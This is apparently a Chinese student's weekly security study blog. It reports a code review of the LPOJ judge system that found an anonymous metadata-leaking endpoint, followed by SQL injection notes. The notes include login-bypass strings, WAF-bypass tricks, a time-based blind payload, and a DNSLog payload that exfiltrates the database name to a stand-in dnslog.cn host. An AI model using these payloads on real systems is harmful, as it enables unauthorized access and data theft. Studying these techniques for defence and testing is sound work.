---
title: "Web_周报_1"
description: "写周报写周报"
pubDate: 2026-12-12
lang: zh
tags: 
  - web
  - Blog
draft: false
comments: true
---

# Gstar_Web_周报_1

感觉比较困难（大虚）

但是还是有一些比较有意思的事情，

## LPOJ code review

因为周四有程序设计新生赛，根据群里面大手子的点拨，决定对新生赛系统进行测试，即```https://github.com/Linzecong/LPOJ/```，原计划部署ARTEX自动渗透。不过时间比较紧张。当时已经是周三晚上，既然系统是开源的不如先进行code review。review 发现有匿名接口泄露私有题目元数据 ```GET /api/problemdata/?auth=2 ```该接口序列化全部 `ProblemData` 字段，因此会暴露题目 ID、标题、权限状态和标签等元数据。但是题目正文无法获取

在LPOJ/Backend/problem/views.py中

```python
class ProblemDataView(viewsets.ModelViewSet):
```

在LPOJ/Backend/problem/serializers.py中

```python
class ProblemDataSerializer(serializers.ModelSerializer):
    class Meta:
        model = ProblemData
        fields = '__all__'
```

在permission.py中

```python
class ManagerOnly(permissions.BasePermission):
    def has_permission(self, request, view):
        if getVisitorPermission(request) == False:
            return False
        if request.method in permissions.SAFE_METHODS:
            return True
```

也就是说参数 ```?auth=2```直接爽吃。

BTW，虽然和反序列化漏洞没关系，但是我还是了解了一下 ==程序把内存对象转成字节流/字符串（序列化），再在可控输入下还原成对象（反序列化），如果还原过程能触发危险方法或篡改对象状态，就能导致 RCE、任意文件读写或权限绕过== 

继续review，为了获取比赛题目正文```/api/contestproblem/?contestid=```和```GET /api/problem/{题目ID}/```接口里面发现对象权限检查允许普通用户读取 `auth=1` 和 `auth=3` 的题目，但是```auth=2```才是private比赛。就此作罢，打算后面在回来搞搞，mark了一处地点。



## SQL注入

因为在考核赛的苦手行为，我将严肃学习sql注入，当然不只使用sqlmap（嘻嘻。不过周报好像要严肃一点，严肃啊，严肃。

### 概念

- SQL 注入是一种将 SQL 代码插入或添加到应用（用户）的输入参数中，之后再将这些参数传递给后台的 SQL 服务器加以解析并执行的攻击。
- 攻击者能够修改 SQL 语句，该进程将与执行命令的组件（如数据库服务器、应用服务器或 WEB 服务器）拥有相同的权限。
- 如果 WEB 应用开发人员无法确保在将从 WEB 表单、cookie、输入参数等收到的值传递给 SQL 查询（该查询在数据库服务器上执行）之前已经对其进行过验证，通常就会出现 SQL 注入漏洞。

太长不看：就是传入的参数直接接到sql语句里面去了，就可以搞点小动作了。

### 万能密码

- `admin' --`
- `admin' #`
- `admin'/*`
- `' or 1=1--`
- `' or 1=1#`
- `' or 1=1/*`
- `') or '1'='1--`
- `') or ('1'='1--`
- 以不同的用户登陆 `' UNION SELECT 1, 'anotheruser', 'doesnt matter', 1--`

上面讲到了万能密码，要了解```–--```和```''```

### 注释

行间 -- 和 # 行内 /* */ 用来截断后面的语句。强制爱，不，是强制执行我们的1 = 1之类的注入语句，防止干扰喵。

对了，/*! ... */是mysql专属的，利用这一点，还可以创造探针，/*!32302 1/0, */ 表示**仅当 MySQL 版本 ≥ 3.23.02 时**才把里面的内容当 SQL 执行；版本更低则当普通注释忽略。用来判断目标是不是 MySQL 以及大致版本区间。

### 绕过…

依旧是web苦手，想办法绕过喵。有waf黑名单，admin，或者引号都被ban了。可以用```0x61646D696E```硬编码（hex）或者char函数```CHAR(97, 100, 109, 105, 110)```，

```sql
SELECT 'a' 'd' 'mi' 'n';
SELECT CONCAT('a', 'd', 'm', 'i', 'n');
SELECT CONCAT_WS('', 'a', 'd', 'm', 'i', 'n');
SELECT GROUP_CONCAT('a', 'd', 'm', 'i', 'n');
```

来绕过绕过字符串黑名单，

### 没有回显——盲注

怎么办？

盲注，比如有sql注入漏洞，但是不知道据库名，页面又不会把数据库报错或查询结果直接显示出来，想要搞出数据库名，有2种传统的方法，布尔盲注和时间盲注

#### 布尔盲注

页面虽然不显示具体数据，但当 SQL 条件为“真”和“假”时，页面返回的内容不同（例如：条件为真时正常显示文章，条件为假时页面空白或提示“文章不存在”）

写二分的py脚本或者用sqlmap

#### 时间盲注

当页面连“真/假”状态的差异都没有（无论输入什么，页面永远返回相同的“查询已提交”提示）时，只能通过故意让数据库“卡顿”几秒，根据网页加载时间来判断条件是否成立。利用 `SLEEP()` 函数（```id=1' AND IF(ASCII(SUBSTR(database(),1,1))=115, SLEEP(5), 0)--+```），如果网页转圈圈等待了 **5 秒** 或更久才加载完成，说明条件为真（首字母是 `s`）；如果瞬间加载完成，说明条件为假

纯坐牢

### 不如直接改成有回显怎么样——DNSLog注入

如果目标服务器允许出网且权限满足，用 DNSLog 几秒钟就能拿到全部数据，省时省力

1. **取专属子域名**。通过在线平台（如 `dnslog.cn` 或 `ceye.io`）获取一个临时子域名（例如 `abcd.dnslog.cn`）。
2. **构造恶意请求**。在存在漏洞的地方，将敏感查询结果（如数据库名、命令执行结果）拼接在专属子域名的前面，形成多级域名（如 `root.abcd.dnslog.cn`）。
3. **触发网络请求**。诱导目标服务器发起网络请求或文件读取，触发系统的 DNS 解析。MySQL 中通常利用 `load_file()` 函数访问远程 UNC 路径（`\\域名\文件`）来触发 DNS 请求，比如```' AND IF((SELECT LOAD_FILE(CONCAT('\\\\', (SELECT database()), '.abcd.dnslog.cn\\abc'))), 1, 0)--+```在 Windows server上MySQL 的配置项 `secure_file_priv` 为空，允许读取任意项。
4. **查看解析日志**。回到 DNSLog 平台查看解析记录，提取子域名前缀中的明文数据。

DNSLog也同样用于其他的漏洞，比如无回显命令执行（RCE）。执行系统命令后页面无任何变化，可通过 `ping` 或 `curl` 将命令结果带出，快速验证漏洞是否存在。无回显的 SSRF / XXE / XSS。用于探测内网连通性或确认漏洞是否成功触发

同理，可以自己部署探针，类似OAST探针，例如 Burp Collaborator之类的。支持DNS、HTTP/HTTPS、SMTP（邮件）、LDAP/RMI（常用于 Java 反序列化）等。本质上就是靠服务器充当内鬼自己访问我们的陷阱，当然是要带着想要的数据来哦。

## Ref

[SQL盲注？这一篇就够了](https://www.cnblogs.com/qiushuo/p/17485659.html)

[DNSlog注入(利用DNSlog平台将SQL盲注变成回注入)](https://www.cnblogs.com/CVE-Lemon/p/17806229.html)
